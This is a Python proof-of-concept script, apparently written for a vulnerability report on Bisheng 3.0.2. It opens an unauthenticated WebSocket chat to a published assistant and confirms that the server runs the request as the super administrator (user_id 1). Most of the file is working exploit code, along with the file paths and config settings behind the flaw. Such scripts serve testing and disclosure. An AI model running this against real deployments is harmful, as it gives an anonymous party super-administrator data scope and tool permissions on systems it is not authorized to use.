# -*- coding: utf-8 -*-
"""exp_v4_anon_super.py -- vuln-4: anonymous super-admin execution
(a published application runs with super-administrator identity)
=====================================================================
Location: bisheng/public_endpoints/api/router.py (router_public, prefix=/api/v3, no auth)
      bisheng/public_endpoints/api/endpoints/assistant.py:34  WS /api/v3/assistant/chat/{id}
      bisheng/public_endpoints/domain/services/guest_policy.py:_load_default_operator()
      bisheng/initdb_config.yaml: default_operator.user: 1 + enable_guest_access: true
Problem: an anonymous visitor connecting to ws://.../api/v3/assistant/chat/{id}
      (with no credential at all) can chat with a published application; the
      platform executes the request as default_operator (user_id=1, the super
      administrator) -- the visitor obtains the super administrator's full data
      scope and tool permissions, and consumes the LLM for free.
Verdict criteria:
  1) the anonymous WS connection succeeds (no cookie/token/Authorization)
  2) the chat returns a glm-5.3 answer
  3) server messages carry "user_id": 1 (executed as the super administrator)
"""
import asyncio
import json
import sys
import time
import uuid

import websockets

from exp_common import WS_V3, banner, ensure_service, verdict

ASSISTANT_ID = "0f95440431774f24a978a19eaaccda74"


async def ws_chat():
    uri = "%s/assistant/chat/%s" % (WS_V3, ASSISTANT_ID)
    marker = "MTF-" + uuid.uuid4().hex[:8].upper()
    async with websockets.connect(uri, open_timeout=15) as ws:
        # connected successfully with no credential at all
        await ws.send(json.dumps({"inputs": {"input":
            "In one sentence, describe who you are, and append this token "
            "verbatim at the end of your answer: %s" % marker}}))
        user_ids = set()
        answer = ""
        t0 = time.time()
        while time.time() - t0 < 40:
            try:
                raw = await asyncio.wait_for(ws.recv(), timeout=8)
            except asyncio.TimeoutError:
                break
            try:
                d = json.loads(raw)
            except Exception:
                continue
            if "user_id" in d and d["user_id"]:
                user_ids.add(d["user_id"])
            if d.get("category") == "answer" and d.get("type") in ("end_cover", "end"):
                answer = d.get("message", "") or answer
            if d.get("type") == "close" and d.get("category") == "processing":
                break
        return user_ids, answer, marker


def main():
    banner("Bisheng 3.0.2 vulnerability #4: anonymous super-admin execution "
           "(published application runs as super administrator)")
    print("Location: WS /api/v3/assistant/chat/{id} (public_endpoints, no authentication)")
    print("Config: default_operator.user: 1 (super admin) + enable_guest_access: true")
    if not ensure_service():
        sys.exit("[!] target bisheng service unavailable")

    try:
        user_ids, answer, marker = asyncio.run(ws_chat())
    except Exception as e:
        print("[!] WS error:", type(e).__name__, e)
        verdict({"anonymous WS connection succeeded": False,
                 "chat returned the super-admin user_id": False})
        return

    print("[1] anonymous WS connection succeeded (no cookie / token / Authorization)")
    print("[2] glm-5.3 answer:", answer[:200])
    print("[3] server-side user_id set:", user_ids)

    results = {
        "anonymous WS connection succeeded (no credential)": True,
        "glm-5.3 chat returned an answer": bool(answer),
        "server messages carry user_id: 1 (super-admin execution)": 1 in user_ids,
    }
    verdict(results)


if __name__ == "__main__":
    main()
